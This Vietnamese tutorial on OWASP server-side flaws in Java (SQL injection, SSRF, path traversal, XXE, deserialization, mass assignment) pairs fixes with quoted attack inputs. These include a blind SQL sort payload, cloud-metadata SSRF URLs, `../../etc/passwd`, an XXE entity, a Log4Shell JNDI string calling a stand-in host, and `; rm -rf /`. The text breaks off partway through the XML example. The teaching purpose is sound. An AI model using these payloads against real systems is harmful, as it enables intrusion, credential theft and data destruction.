---
id: art-owasp-injection-ssrf
slug: owasp-injection-ssrf
title: "OWASP cho backend Java: injection, SSRF, path traversal, XXE và deserialization"
summary: "Các lỗ hổng phía server hay gặp trong Java: SQL injection trong JPA và ORDER BY động, command, log và SpEL injection, SSRF tới metadata cloud, path traversal, XXE, deserialization không an toàn, mass assignment."
topic: security
subtopic: "Nâng cao"
level: advanced
readTimeMin: 33
tags: [owasp, sql-injection, ssrf, path-traversal, xxe, deserialization, mass-assignment, jpa]
updatedAt: 2026-11-13
relatedQuestions: [q-security-05, q-security-26, q-security-27]
relatedArticles: [authorization-models, web-security-xss-csrf-cors, threat-modeling-secure-sdlc]
---

Phần lớn lỗ hổng phía server có chung một gốc: dữ liệu từ bên ngoài được một bộ thông dịch nào đó **hiểu như lệnh**. Bộ thông dịch có thể là database (SQL), shell, bộ phân tích XML, thư viện log, bộ giải mã đối tượng Java, hay chính server khi nó đi gọi một URL do người dùng đưa. Dùng JPA không làm SQL injection biến mất; nó chỉ chuyển chỗ lỗi sang `ORDER BY` động và truy vấn native. Bài này đi qua các lỗ hổng phía server trong danh sách OWASP Top 10 với góc nhìn của lập trình viên Java, cùng cách sửa đúng gốc.

## 1. Tổng quan: các lỗ hổng phía server và điểm chung của chúng

Mục này trả lời: các lỗ hổng injection, SSRF, path traversal có điểm chung gì, OWASP xếp chúng ở đâu, và vì sao "validate đầu vào" không đủ.

### 1.1 Vấn đề cần giải quyết

Kết quả một đợt kiểm thử xâm nhập (pentest) trên các service của **ShopNow**:

- Trang báo cáo cho người bán nhận tham số `sort=created_at`; giá trị được ghép thẳng vào `ORDER BY` của truy vấn native. Kẻ kiểm thử dùng biểu thức `CASE WHEN` để dò từng ký tự của bảng khác.
- Tính năng "nhập URL ảnh sản phẩm": server tải ảnh từ URL người bán đưa. Đưa vào `http://169.254.169.254/latest/meta-data/iam/security-credentials/` là server trả về thông tin đăng nhập tạm thời của role cloud.
- Endpoint tải hoá đơn `GET /invoices?file=INV-5001.pdf`; đổi thành `../../../../etc/passwd` thì đọc được file hệ thống.
- API cập nhật hồ sơ người bán bind thẳng JSON vào entity; thêm `"verified": true` vào body là tài khoản được đánh dấu đã xác minh.
- Chức năng nhập danh mục từ file XML của đối tác dùng `DocumentBuilderFactory` mặc định; một file XML có thực thể ngoài đọc được file cấu hình của server.

### 1.2 Các lỗ hổng này là gì

**Injection**: dữ liệu không đáng tin được ghép vào một **câu lệnh** cho bộ thông dịch, và một phần dữ liệu thoát ra khỏi vai trò "dữ liệu" để thành "lệnh". SQL injection, command injection, LDAP injection, injection vào biểu thức (SpEL, OGNL), vào template, vào log đều là cùng một mẫu.

**SSRF** (*Server-Side Request Forgery*): kẻ tấn công khiến **server** gửi request tới đích do họ chọn, tận dụng vị trí mạng và quyền của server (mạng nội bộ, metadata cloud).

**Path traversal**: dữ liệu được ghép vào **đường dẫn file**, và `../` đưa đường dẫn ra khỏi thư mục cho phép.

**XXE** và **deserialization không an toàn**: bộ phân tích XML hoặc bộ giải mã đối tượng thực hiện những hành động mạnh (đọc file, tạo đối tượng tuỳ ý) theo chỉ dẫn nằm **trong dữ liệu**.

Trong OWASP Top 10 bản 2021, chúng thuộc **A03 Injection**, **A10 SSRF**, **A08 Software and Data Integrity Failures** (deserialization), **A05 Security Misconfiguration** (XXE do cấu hình mặc định), và **A01 Broken Access Control** (path traversal, mass assignment).

Hình dung một thư ký điền phiếu theo mẫu "Chuyển cho phòng ___ tài liệu ___". Nếu khách viết vào ô trống "kế toán tài liệu A; đồng thời chuyển cho tôi toàn bộ hồ sơ lương", và thư ký đọc nguyên câu như một chỉ thị, đó là injection. Cách sửa không phải dạy thư ký nhận diện mọi câu gian lận, mà là dùng phiếu có ô riêng mà nội dung trong ô **không bao giờ** được đọc như chỉ thị (tham số hoá).

### 1.3 Dùng để làm gì

Hiểu các lỗ hổng này giúp:

- **Viết code đúng từ đầu**: chọn API an toàn mặc định (tham số bind, `ProcessBuilder` với danh sách tham số, bộ phân tích XML đã cấu hình).
- **Review code**: nhận ra các mẫu nguy hiểm (ghép chuỗi vào câu lệnh, URL hay đường dẫn do người dùng đưa).
- **Thiết kế phòng thủ nhiều lớp**: quyền database tối thiểu, kiểm soát lưu lượng ra ngoài, IMDSv2, để một lỗi không thành thảm hoạ.

### 1.4 Vì sao "validate đầu vào" không đủ

Kiểm tra đầu vào giảm bề mặt tấn công, nhưng:

- Dữ liệu hợp lệ vẫn có thể phá câu lệnh ghép chuỗi (tên `O'Brien`).
- Danh sách chặn luôn thiếu: có vô số cách mã hoá một địa chỉ IP, một dấu `/`, một từ khoá SQL.
- Cùng một dữ liệu đi tới nhiều nơi (SQL, HTML, log), mỗi nơi có quy tắc riêng.

Cách sửa gốc là **tách kênh dữ liệu khỏi kênh lệnh** (tham số hoá), và khi không tách được (tên cột, URL), dùng **danh sách cho phép** chứ không phải danh sách chặn.

### 1.5 Bài viết này đi qua những gì

**Nên đọc trước:** [Mô hình phân quyền](authorization-models), [XSS, CSRF, CORS](web-security-xss-csrf-cors), [Nền tảng bảo mật](security-fundamentals).

- **Mục 2**: thuật ngữ.
- **Mục 3**: bản chất của injection và tham số hoá; SQL injection trong JPA và Hibernate; command, log, SpEL injection; SSRF; path traversal và upload; XXE và deserialization; mass assignment.
- **Mục 4**: sắp xếp động an toàn, truy vấn tìm kiếm động, tải ảnh từ URL chống SSRF, tải file chống path traversal, nhập XML an toàn, kiểm chứng bằng test và công cụ.
- **Mục 5–7**: bẫy; so sánh; vận hành.
- **Mục 8**: cách trả lời phỏng vấn.

## 2. Khái niệm nền và thuật ngữ

| Thuật ngữ | Giải thích | Ví dụ |
|---|---|---|
| **Tham số hoá** | Gửi dữ liệu tách khỏi câu lệnh | `PreparedStatement` với `?` |
| **Second-order injection** | Dữ liệu độc được lưu trước, gây lỗi khi dùng sau | Tên lưu vào DB rồi ghép vào báo cáo |
| **Blind injection** | Không thấy kết quả trực tiếp, dò qua thời gian hoặc hành vi | `CASE WHEN ... THEN pg_sleep(5)` |
| **SSRF** | Server gửi request tới đích do kẻ tấn công chọn | URL ảnh trỏ vào metadata cloud |
| **IMDS** | Dịch vụ metadata của máy ảo cloud | `169.254.169.254` |
| **DNS rebinding** | Tên miền đổi IP giữa lúc kiểm tra và lúc kết nối | Lần đầu IP công khai, lần sau IP nội bộ |
| **Path traversal** | Thoát khỏi thư mục cho phép bằng `../` | `file=../../etc/passwd` |
| **XXE** | Thực thể ngoài trong XML đọc file hoặc gọi URL | `<!ENTITY x SYSTEM "file:///etc/passwd">` |
| **Gadget chain** | Chuỗi lớp có sẵn trên classpath bị lợi dụng khi giải mã đối tượng | Commons Collections |
| **Mass assignment** | Bind dữ liệu request vào trường không được phép sửa | `"verified": true` |

**Mô hình tư duy:** với mỗi chỗ dữ liệu từ bên ngoài đi vào, hỏi "**ai sẽ thông dịch** chuỗi này, và nó có thể làm gì". Nếu câu trả lời là "một bộ thông dịch có khả năng mạnh" (SQL, shell, XML có DTD, `ObjectInputStream`, HTTP client của server), dữ liệu phải đi qua kênh không thể thành lệnh, hoặc bị giới hạn bởi danh sách cho phép.

## 3. Cơ chế hoạt động

Mục này đi qua từng nhóm lỗ hổng: cơ chế tấn công, vì sao nó xảy ra trong code Java thường gặp, và cách phòng thủ đúng gốc.

### 3.1 Bản chất của injection và tham số hoá

Với ghép chuỗi:

```text
"SELECT * FROM products WHERE name = '" + q + "'"
q = x' OR '1'='1          →  SELECT * FROM products WHERE name = 'x' OR '1'='1'
```

Database nhận **một chuỗi duy nhất** và phân tích cú pháp toàn bộ; nó không biết phần nào là của lập trình viên, phần nào là của người dùng.

Với tham số hoá, ở mức giao thức: driver PostgreSQL dùng **extended query protocol**, gửi câu lệnh có placeholder (`$1`) trong thông điệp `Parse`, rồi gửi giá trị trong thông điệp `Bind` **riêng biệt**. Database phân tích cú pháp câu lệnh **trước** khi thấy dữ liệu; dữ liệu không bao giờ đi qua bộ phân tích cú pháp SQL. Dù chứa `' OR '1'='1`, nó chỉ là một giá trị chuỗi để so sánh.

Giới hạn của tham số hoá: chỉ **giá trị** được tham số hoá. **Định danh** (tên bảng, tên cột), **từ khoá** (`ASC`, `DESC`), và cấu trúc câu lệnh không thể là tham số. Đây chính là những chỗ còn lại của SQL injection trong code hiện đại.

Hệ quả thực tế: quy tắc đơn giản: giá trị đi qua tham số bind; định danh và từ khoá chỉ được chọn từ **danh sách cố định trong code**, theo khoá do người dùng gửi.

### 3.2 SQL injection trong JPA và Hibernate

JPA an toàn khi dùng đúng:

1. **Derived query** (`findByEmail`), **JPQL với tham số** (`where p.name = :name`), **Criteria API**, **Specification** của Spring Data: giá trị luôn là tham số bind.
2. **Truy vấn native với tham số** (`nativeQuery = true` và `:name`): cũng an toàn.

Những chỗ vẫn bị tiêm:

1. **Ghép chuỗi vào JPQL**: `em.createQuery("from Product where name = '" + q + "'")`. JPQL được Hibernate dịch sang SQL; ghép chuỗi vào JPQL nguy hiểm như ghép vào SQL (gọi là HQL injection), dù khả năng có giới hạn hơn.
2. **Ghép chuỗi vào truy vấn native**, nhất là truy vấn báo cáo phức tạp được viết tay.
3. **`ORDER BY` động**: tên cột từ request ghép vào câu lệnh. Spring Data `Sort.by(property)` với repository dẫn xuất sẽ kiểm tra thuộc tính có tồn tại trên entity, nhưng `JpaSort.unsafe(...)` và `Sort` dùng trong `@Query` native thì không.
4. **`LIKE` với ký tự đại diện**: không phải injection theo nghĩa thoát lệnh, nhưng người dùng gửi `%` hay `_` làm truy vấn quét toàn bảng (từ chối dịch vụ) hoặc khớp sai ý; cần escape.
5. **Second-order**: dữ liệu an toàn lúc lưu (đã tham số hoá), nhưng sau đó được đọc ra và **ghép** vào một câu lệnh khác (job báo cáo, script bảo trì).

```flow
title: SQL injection qua tham số sắp xếp và cách danh sách cho phép chặn lại
actors: Kẻ tấn công, ReportController, ReportRepository, PostgreSQL
Kẻ tấn công -> ReportController: GET /api/reports/sales?sort=(CASE WHEN (SELECT substr(password_hash,1,1) FROM users LIMIT 1)='$' THEN total ELSE id END) | Blind injection: thứ tự kết quả thay đổi theo điều kiện bí mật.
ReportController -> ReportRepository: code cũ: "... ORDER BY " + sort | Định danh không tham số hoá được, nên lập trình viên đã ghép chuỗi.
ReportRepository -> PostgreSQL: câu lệnh chứa biểu thức của kẻ tấn công | Dò từng ký tự bằng cách so sánh thứ tự trả về.
note: Code sửa: sort chỉ là khoá trong danh sách cho phép
Kẻ tấn công -> ReportController: GET /api/reports/sales?sort=(CASE WHEN ...)
ReportController -> ReportController: SORTABLE.get(sort) không có: trả 400 | Không có chuỗi nào từ request đi vào SQL.
Kẻ tấn công -> ReportController: GET /api/reports/sales?sort=total&dir=desc | Yêu cầu hợp lệ.
ReportController -> ReportRepository: ORDER BY o.total DESC từ hằng trong code | Cột và hướng đều lấy từ bảng ánh xạ cố định.
ReportRepository -> PostgreSQL: câu lệnh cố định + tham số bind cho store_id, khoảng ngày
```

Hệ quả thực tế: khi review, tìm mọi chỗ có `+` hoặc `String.format` trong chuỗi truy vấn, `createNativeQuery` với chuỗi động, `JpaSort.unsafe`. Lớp bảo vệ thứ hai là tài khoản database với quyền tối thiểu (bài [Nền tảng bảo mật](security-fundamentals)): tài khoản báo cáo không đọc được bảng `users`.

### 3.3 Command, log và expression injection

**Command injection**: `Runtime.exec("convert " + fileName + " out.png")` hay `new ProcessBuilder("sh", "-c", cmd)` với dữ liệu người dùng. Shell hiểu `;`, `|`, `$(...)`, nên `a.jpg; rm -rf /` chạy hai lệnh. Cách đúng:

1. Tránh gọi chương trình ngoài nếu có thư viện Java tương đương.
2. Nếu phải gọi, dùng `ProcessBuilder` với **danh sách tham số**, **không qua shell**: mỗi phần tử là một đối số riêng, không được phân tích lại. Vẫn cần chặn đối số bắt đầu bằng `-` (bị hiểu như tuỳ chọn) bằng cách thêm `--` hoặc kiểm tra.

**Log injection**: dữ liệu chứa ký tự xuống dòng tạo ra dòng log giả (`\n2026-11-13 INFO Admin login successful`). Log có cấu trúc dạng JSON (bài [Observability](system-design-observability)) tự escape ký tự xuống dòng; với log văn bản, loại bỏ `\r` và `\n` khỏi dữ liệu người dùng.

Một biến thể nghiêm trọng là khi **thư viện log tự thông dịch** nội dung: lỗ hổng Log4Shell (CVE-2021-44228, Log4j 2 trước 2.15.0) cho phép chuỗi `${jndi:ldap://evil/x}` trong **bất kỳ** dữ liệu nào được log kích hoạt tra cứu JNDI và tải code từ xa. Bài học: bộ thông dịch có thể nằm ở chỗ không ngờ tới, và cập nhật phụ thuộc là một phần của phòng thủ.

**Expression injection**: đánh giá biểu thức SpEL, OGNL, MVEL, hay template (Freemarker, Velocity) **có chứa dữ liệu người dùng**. SpEL với `StandardEvaluationContext` truy cập được mọi lớp Java (`T(java.lang.Runtime).getRuntime().exec(...)`). Nếu phải đánh giá biểu thức do người dùng cung cấp (công thức giảm giá tuỳ chỉnh), dùng `SimpleEvaluationContext` (không có tham chiếu kiểu, không gọi constructor, không truy cập bean), hoặc tốt hơn là một ngôn ngữ biểu thức giới hạn tự định nghĩa.

Hệ quả thực tế: mẫu chung là "chuỗi từ người dùng đi vào một API nhận **chuỗi lệnh**". Tìm các API đó trong code (`exec`, `-c`, `parseExpression`, `Template` từ chuỗi) và thay bằng API nhận dữ liệu có cấu trúc.

### 3.4 SSRF: server đi gọi URL do người dùng chọn

Nhiều tính năng hợp lệ khiến server tải một URL: nhập ảnh từ URL, xem trước liên kết, webhook (server gọi URL đối tác đăng ký), nhập dữ liệu từ URL, chuyển đổi tài liệu. Nếu kẻ tấn công chọn URL, họ có thể:

1. **Đọc metadata cloud**: `http://169.254.169.254/` trên AWS, GCP, Azure trả thông tin máy và, nguy hiểm nhất, **thông tin đăng nhập tạm thời** của role gắn với máy. Với role có quyền đọc S3, đó là lối vào toàn bộ dữ liệu.
2. **Gọi dịch vụ nội bộ** không có xác thực vì "chỉ nằm trong mạng riêng": trang quản trị, Actuator, Elasticsearch, Redis qua giao thức `gopher://`.
3. **Quét mạng nội bộ** bằng cách đo thời gian phản hồi.

Kẻ tấn công vượt qua kiểm tra đơn giản bằng:

- **Cách viết IP khác**: `http://2852039166/` (số thập phân), `http://0xA9FEA9FE/`, `http://[::ffff:169.254.169.254]/`, `http://169.254.169.254.nip.io/`.
- **Chuyển hướng**: URL công khai hợp lệ trả `302 Location: http://169.254.169.254/...`, và HTTP client tự đi theo.
- **DNS rebinding**: tên miền của kẻ tấn công trả IP công khai lúc server kiểm tra, rồi trả IP nội bộ lúc server kết nối (TTL bằng 0).
- **Khác biệt bộ phân tích URL**: `http://evil.example@169.254.169.254/` hay `http://169.254.169.254#@shopnow.vn` được thư viện kiểm tra và thư viện kết nối hiểu khác nhau.

```flow
title: SSRF: tính năng nhập URL ảnh bị dùng để đọc metadata cloud, và các lớp chặn
actors: Kẻ tấn công, ImageImportService, Egress proxy, Metadata 169.254.169.254
Kẻ tấn công -> ImageImportService: POST /api/products/9001/image-url {url: "http://img.evil.example/a.png"} | Tên miền trông vô hại.
ImageImportService -> ImageImportService: kiểm tra scheme https, cổng 443: sai, từ chối http | Lớp 1: chỉ https, chỉ cổng chuẩn.
Kẻ tấn công -> ImageImportService: url https://img.evil.example/a.png | DNS của tên miền này trả 169.254.169.254.
ImageImportService -> ImageImportService: phân giải DNS: địa chỉ link-local: từ chối | Lớp 2: kiểm tra mọi IP phân giải được, chặn dải nội bộ.
Kẻ tấn công -> ImageImportService: url https://cdn.public-host.example/a.png trả 302 tới metadata | Vượt kiểm tra ban đầu bằng chuyển hướng.
ImageImportService -> Egress proxy: tải ảnh qua proxy, không tự đi theo chuyển hướng | Lớp 3: chuyển hướng bị coi là lỗi, hoặc được kiểm tra lại từ đầu.
Egress proxy -x Metadata 169.254.169.254: proxy kiểm tra IP thực tế lúc kết nối: chặn | Lớp 4: chặn tại thời điểm kết nối, kháng DNS rebinding.
note Metadata 169.254.169.254: lớp 5: IMDSv2 yêu cầu PUT lấy token và giới hạn hop, request GET thường bị từ chối
```

Hệ quả thực tế: không có một kiểm tra đơn lẻ nào đủ. Phòng thủ tốt nhất theo thứ tự: không tải URL do người dùng đưa nếu có thể (người bán tải file ảnh lên thay vì đưa URL); nếu phải tải, dùng danh sách tên miền cho phép; nếu không giới hạn được tên miền, kiểm tra IP sau khi phân giải, không đi theo chuyển hướng, giới hạn kích thước và thời gian, và **cưỡng chế ở lớp mạng** (egress proxy, network policy, IMDSv2).

### 3.5 Path traversal và upload file

Ghép tên file từ request vào đường dẫn:

```text
Paths.get("/data/invoices/" + file)      file = ../../../etc/passwd   →   /etc/passwd
```

Biến thể: mã hoá (`..%2f`, `%2e%2e/`), đường dẫn tuyệt đối (`/etc/passwd` khi dùng `resolve`, vì `base.resolve("/etc/passwd")` trả về chính `/etc/passwd`), dấu `\` trên Windows, ký tự null ở các hệ thống cũ.

Phòng thủ:

1. **Không dùng tên file từ người dùng làm đường dẫn**. Lưu file theo id do server sinh (UUID), lưu tên gốc trong database chỉ để hiển thị.
2. Nếu buộc phải dùng: `base.resolve(name).normalize()` rồi kiểm tra kết quả `startsWith(base)` (so sánh `Path`, không so sánh chuỗi), và từ chối đường dẫn tuyệt đối.
3. **Phân quyền trên đối tượng**: hoá đơn 5001 thuộc khách nào (bài [Mô hình phân quyền](authorization-models)); path traversal thường đi cùng IDOR.
4. **Upload**: giới hạn kích thước, kiểm tra loại bằng nội dung (magic bytes) chứ không bằng phần mở rộng hay `Content-Type` client gửi, lưu ngoài thư mục được phục vụ trực tiếp, phục vụ lại từ tên miền riêng với `Content-Disposition: attachment` khi không phải ảnh.
5. **Giải nén**: kiểm tra từng mục trong file zip không thoát khỏi thư mục đích (*zip slip*) và giới hạn tổng kích thước sau giải nén (*zip bomb*).

Hệ quả thực tế: object storage (S3) với khoá do server sinh loại bỏ phần lớn vấn đề đường dẫn; vẫn phải kiểm tra quyền trước khi tạo URL tải xuống có chữ ký.

### 3.6 XXE và deserialization không an toàn

**XXE**: XML cho phép khai báo DTD với **thực thể ngoài**:

```text
<?xml version="1.0"?>
<!DOCTYPE catalog [ <!ENTITY secret SYSTEM "file:///app/config/application.yml"> ]>
<catalog><product><name>&secret;</name></product></catalog>
```

Bộ phân tích XML của JDK (`DocumentBuilderFactory`, `SAXParserFactory`, `XMLInputFactory`) **mặc định xử lý DTD**; tuỳ phiên bản và cấu hình, thực thể ngoài có thể được nạp, đọc file cục bộ hoặc gọi URL (SSRF). Thực thể lồng nhau còn gây từ chối dịch vụ (*billion laughs*). Phòng thủ: cấm DTD hoàn toàn (`disallow-doctype-decl`), hoặc tắt thực thể ngoài và bật xử lý an toàn (mục 4.5). Jackson XML và JAXB với cấu hình mặc định của các bản gần đây an toàn hơn, nhưng nên kiểm tra tường minh.

**Deserialization không an toàn**: `ObjectInputStream.readObject()` tạo đối tượng theo **tên lớp ghi trong dữ liệu**, và gọi các method như `readObject`, `readResolve` của chúng. Kẻ tấn công ghép các lớp có sẵn trên classpath (thư viện phổ biến) thành **gadget chain** dẫn tới thực thi lệnh, ngay trong lúc giải mã, trước khi code của bạn kịp kiểm tra kiểu. Phòng thủ:

1. **Không dùng Java serialization cho dữ liệu từ bên ngoài**; dùng JSON hay Protobuf với schema rõ ràng.
2. Nếu bắt buộc (hệ thống cũ, một số thư viện cache hay session), cấu hình **`ObjectInputFilter`** (JEP 290) chỉ cho phép danh sách lớp cụ thể và giới hạn độ sâu, số đối tượng.
3. **Jackson**: không bật `activateDefaultTyping` cho dữ liệu không tin cậy, không dùng `@JsonTypeInfo(use = Id.CLASS)` với kiểu cơ sở rộng như `Object`; dùng `Id.NAME` với danh sách lớp con khai báo rõ (`@JsonSubTypes`), hoặc `PolymorphicTypeValidator` giới hạn.

Hệ quả thực tế: cả hai lỗ hổng đều là "bộ phân tích làm nhiều hơn bạn nghĩ theo chỉ dẫn trong dữ liệu". Cấu hình chúng ở chế độ tối thiểu, và quét phụ thuộc để biết thư viện nào trên classpath có gadget đã biết.

### 3.7 Mass assignment

**Mass assignment** xảy ra khi framework bind tự động dữ liệu request vào một đối tượng có những trường người dùng không được phép sửa:

1. Controller nhận `@RequestBody Seller seller` (entity) hoặc bind form vào entity.
2. Jackson gán mọi thuộc tính có trong JSON và có setter hoặc trường tương ứng: `verified`, `commissionRate`, `role`.
3. Service lưu entity: các trường đặc quyền bị thay đổi.

Phòng thủ: **DTO request chỉ chứa trường được phép sửa** (bài [Nền tảng bảo mật](security-fundamentals), mục không tin client), rồi ánh xạ tường minh sang entity; với bind form của Spring MVC, `@InitBinder` và `setAllowedFields`. `@JsonIgnoreProperties` hay `@JsonProperty(access = READ_ONLY)` trên entity là lớp phụ, dễ quên khi thêm trường mới.

Hệ quả thực tế: quy tắc review: **không có entity JPA nào xuất hiện làm tham số `@RequestBody`**. Lỗi này thuộc nhóm phân quyền (A01): người dùng sửa được thuộc tính mà họ không có quyền sửa.

## 4. Sử dụng trong thực tế

Phần này sửa các lỗ hổng mà đợt pentest tìm thấy ở ShopNow, với code có thể dùng lại làm mẫu, và cách kiểm chứng.

### 4.1 Sắp xếp động an toàn cho báo cáo

```java
@RestController
@RequestMapping("/api/reports")
public class SalesReportController {
    private static final Map<String, String> SORTABLE = Map.of(        // khoá từ client -> biểu thức SQL cố định
            "date", "o.created_at",
            "total", "o.total",
            "items", "item_count");
    private final NamedParameterJdbcTemplate jdbc;

    @GetMapping("/sales")
    public List<SalesRow> sales(@RequestParam(defaultValue = "date") String sort,
                                @RequestParam(defaultValue = "desc") String dir,
                                @RequestParam LocalDate from, @RequestParam LocalDate to,
                                @AuthenticationPrincipal Jwt jwt) {
        String column = SORTABLE.get(sort);
        if (column == null) throw new ResponseStatusException(HttpStatus.BAD_REQUEST, "sort không hợp lệ");
        String direction = "asc".equalsIgnoreCase(dir) ? "ASC" : "DESC";   // chỉ hai giá trị cố định

        String sql = """
                SELECT o.id, o.created_at, o.total, count(i.id) AS item_count
                FROM orders o JOIN order_items i ON i.order_id = o.id
                WHERE o.store_id = :store AND o.created_at >= :from AND o.created_at < :to
                GROUP BY o.id
                ORDER BY %s %s, o.id
                LIMIT 500
                """.formatted(column, direction);                         // chỉ hằng trong code được chèn
        return jdbc.query(sql, Map.of("store", storeOf(jwt), "from", from, "to", to.plusDays(1)),
                (rs, i) -> new SalesRow(rs.getLong(1), rs.getObject(2, OffsetDateTime.class),
                                        rs.getBigDecimal(3), rs.getInt(4)));
    }
}
```

Các điểm quyết định:

1. **`formatted` chỉ chèn giá trị lấy từ `SORTABLE` và hai hằng `ASC`, `DESC`**: không có ký tự nào từ request đi vào câu lệnh. Đây là cách hợp lệ duy nhất để có `ORDER BY` động.
2. **Mọi giá trị còn lại là tham số bind** (`:store`, `:from`, `:to`), kể cả `store_id` lấy từ token.
3. **`o.id` làm tiêu chí phụ** để thứ tự ổn định khi phân trang; **`LIMIT`** chặn truy vấn trả hàng triệu dòng.
4. **Tài khoản `report_ro`** chạy truy vấn này chỉ có quyền đọc các bảng cần thiết (bài [Nền tảng bảo mật](security-fundamentals), mục quyền database).

Với Spring Data repository, cách tương đương là ánh xạ khoá sang tên **thuộc tính entity** rồi dùng `Sort.by(Direction, property)` với derived query hoặc JPQL; Spring Data kiểm tra thuộc tính tồn tại. Không dùng `JpaSort.unsafe` với dữ liệu từ request.

### 4.2 Tìm kiếm động bằng Specification và escape LIKE

```java
public final class ProductSpecs {
    public static Specification<Product> nameContains(String q) {
        if (q == null || q.isBlank()) return null;
        String pattern = "%" + escapeLike(q.toLowerCase(Locale.ROOT)) + "%";
        return (root, query, cb) -> cb.like(cb.lower(root.get("name")), pattern, '\\');
    }

    public static Specification<Product> priceBetween(BigDecimal min, BigDecimal max) {
        return (root, query, cb) -> cb.between(root.get("price"), min, max);
    }

    static String escapeLike(String s) {
        return s.replace("\\", "\\\\").replace("%", "\\%").replace("_", "\\_");
    }
}

Page<Product> page = products.findAll(
        Specification.where(ProductSpecs.nameContains(q)).and(ProductSpecs.priceBetween(min, max)),
        PageRequest.of(pageNo, 20, Sort.by("price")));
```

Các điểm quyết định:

1. **Criteria API sinh tham số bind** cho mọi giá trị; điều kiện được ghép bằng đối tượng, không bằng chuỗi.
2. **Escape `%`, `_` và ký tự escape** trong dữ liệu người dùng, khai báo ký tự escape `'\\'` trong `cb.like`; người dùng tìm "50%" sẽ khớp đúng chuỗi "50%".
3. **`LIKE '%...%'` không dùng được chỉ mục B-tree**; với bảng lớn, dùng chỉ mục trigram (`pg_trgm`) hoặc công cụ tìm kiếm riêng, và giới hạn độ dài từ khoá (ví dụ 2–100 ký tự) để chặn truy vấn tốn kém.

### 4.3 Tải ảnh từ URL chống SSRF

```java
@Service
public class SafeImageFetcher {
    private static final Set<String> ALLOWED_TYPES = Set.of("image/jpeg", "image/png", "image/webp");
    private static final long MAX_BYTES = 5 * 1024 * 1024;
    private final HttpClient client = HttpClient.newBuilder()
            .followRedirects(HttpClient.Redirect.NEVER)                  // chuyển hướng: không đi theo
            .connectTimeout(Duration.ofSeconds(3))
            .proxy(ProxySelector.of(new InetSocketAddress("egress-proxy.internal", 3128)))   // lớp mạng
            .build();

    public byte[] fetch(String rawUrl) throws IOException, InterruptedException {
        URI uri = URI.create(rawUrl);
        if (!"https".equals(uri.getScheme()) || uri.getHost() == null || uri.getUserInfo() != null
                || (uri.getPort() != -1 && uri.getPort() != 443)) {
            throw new IllegalArgumentException("Chỉ chấp nhận URL https công khai");
        }
        for (InetAddress addr : InetAddress.getAllByName(uri.getHost())) {   // mọi bản ghi A và AAAA
            if (isInternal(addr)) throw new IllegalArgumentException("Địa chỉ không được phép");
        }
        HttpRequest req = HttpRequest.newBuilder(uri).timeout(Duration.ofSeconds(10)).GET().build();
        HttpResponse<InputStream> res = client.send(req, HttpResponse.BodyHandlers.ofInputStream());
        if (res.statusCode() != 200) throw new IOException("Tải ảnh thất bại: " + res.statusCode());
        String type = res.headers().firstValue("Content-Type").orElse("").split(";")[0].trim();
        if (!ALLOWED_TYPES.contains(type)) throw new IOException("Không phải ảnh");
        try (InputStream in = res.body()) {
            byte[] data = in.readNBytes((int) MAX_BYTES + 1);
            if (data.length > MAX_BYTES) throw new IOException("Ảnh quá lớn");
            return data;                                                       // sau đó giải mã lại ảnh để chắc là ảnh thật
        }
    }

    static boolean isInternal(InetAddress a) {
        if (a.isAnyLocalAddress() || a.isLoopbackAddress() || a.isLinkLocalAddress()
                || a.isSiteLocalAddress() || a.isMulticastAddress()) return true;
        byte[] b = a.getAddress();
        if (b.length == 16 && (b[0] & 0xFE) == 0xFC) return true;            // IPv6 unique local fc00::/7
        if (b.length == 4 && (b[0] & 0xFF) == 100 && (b[1] & 0xC0) == 64) return true;  // 100.64.0.0/10 (CGNAT)
        return false;
    }
}
```

Các điểm quyết định:

1. **Kiểm tra trên địa chỉ IP sau khi phân giải**, không trên chuỗi URL: mọi cách viết IP khác nhau đều quy về cùng một `InetAddress`. `InetAddress` xử lý cả địa chỉ IPv4 nhúng trong IPv6 (`::ffff:169.254.169.254` được nhận ra là IPv4 link-local).
2. **Không đi theo chuyển hướng**: một chuyển hướng được coi là lỗi; nếu cần hỗ trợ, đọc `Location` và chạy lại toàn bộ kiểm tra cho URL mới, giới hạn số lần.
3. **Kiểm tra trong ứng dụng vẫn có khe DNS rebinding** (IP lúc kiểm tra khác IP lúc kết nối). Vì vậy kết nối đi qua **egress proxy** (ví dụ Smokescreen), proxy kiểm tra IP **tại thời điểm kết nối** và chặn dải nội bộ; đây là lớp quyết định, lớp trong ứng dụng là để báo lỗi sớm và rõ ràng.
4. **Giới hạn kích thước, thời gian, loại nội dung**, và giải mã lại ảnh (`ImageIO.read`) rồi mã hoá lại trước khi lưu, để file lưu chắc chắn là ảnh và không mang nội dung lạ.
5. **IMDSv2 bắt buộc** trên mọi máy ảo (`HttpTokens=required`, giới hạn hop bằng 1 cho container), nên dù mọi lớp trên thất bại, request `GET` thường tới metadata không trả thông tin đăng nhập.

### 4.4 Tải hoá đơn chống path traversal

```java
@GetMapping("/api/invoices/{invoiceId}")
public ResponseEntity<Resource> download(@PathVariable UUID invoiceId, @AuthenticationPrincipal Jwt jwt) throws IOException {
    Invoice inv = invoices.findByIdAndCustomerId(invoiceId, Long.parseLong(jwt.getSubject()))
            .orElseThrow(() -> new ResponseStatusException(HttpStatus.NOT_FOUND));      // phân quyền trước

    Path base = Path.of("/data/invoices").toRealPath();
    Path file = base.resolve(inv.getStorageKey() + ".pdf").normalize();              // khoá lưu trữ do server sinh
    if (!file.startsWith(base)) throw new ResponseStatusException(HttpStatus.NOT_FOUND);   // phòng thủ thêm

    return ResponseEntity.ok()
            .contentType(MediaType.APPLICATION_PDF)
            .header(HttpHeaders.CONTENT_DISPOSITION,
                    ContentDisposition.attachment().filename(inv.getDisplayName(), StandardCharsets.UTF_8).build().toString())
            .body(new FileSystemResource(file));
}
```

Các điểm quyết định:

1. **Client gửi id hoá đơn, không gửi tên file**; đường dẫn tạo từ `storageKey` (UUID do server sinh lúc tạo hoá đơn).
2. **`normalize()` rồi `startsWith(base)`** trên đối tượng `Path`: lớp bảo vệ thứ hai nếu sau này có ai đổi cách tạo `storageKey`.
3. **Tên hiển thị** chỉ dùng trong header `Content-Disposition`, được `ContentDisposition` mã hoá đúng chuẩn, không đi vào hệ thống file.

### 4.5 Nhập XML từ đối tác an toàn

```java
public Document parsePartnerCatalog(InputStream xml) throws Exception {
    DocumentBuilderFactory f = DocumentBuilderFactory.newInstance();
    f.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);   // cấm DTD: chặn XXE và billion laughs
    f.setFeature("http://xml.org/sax/features/external-general-entities", false);
    f.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
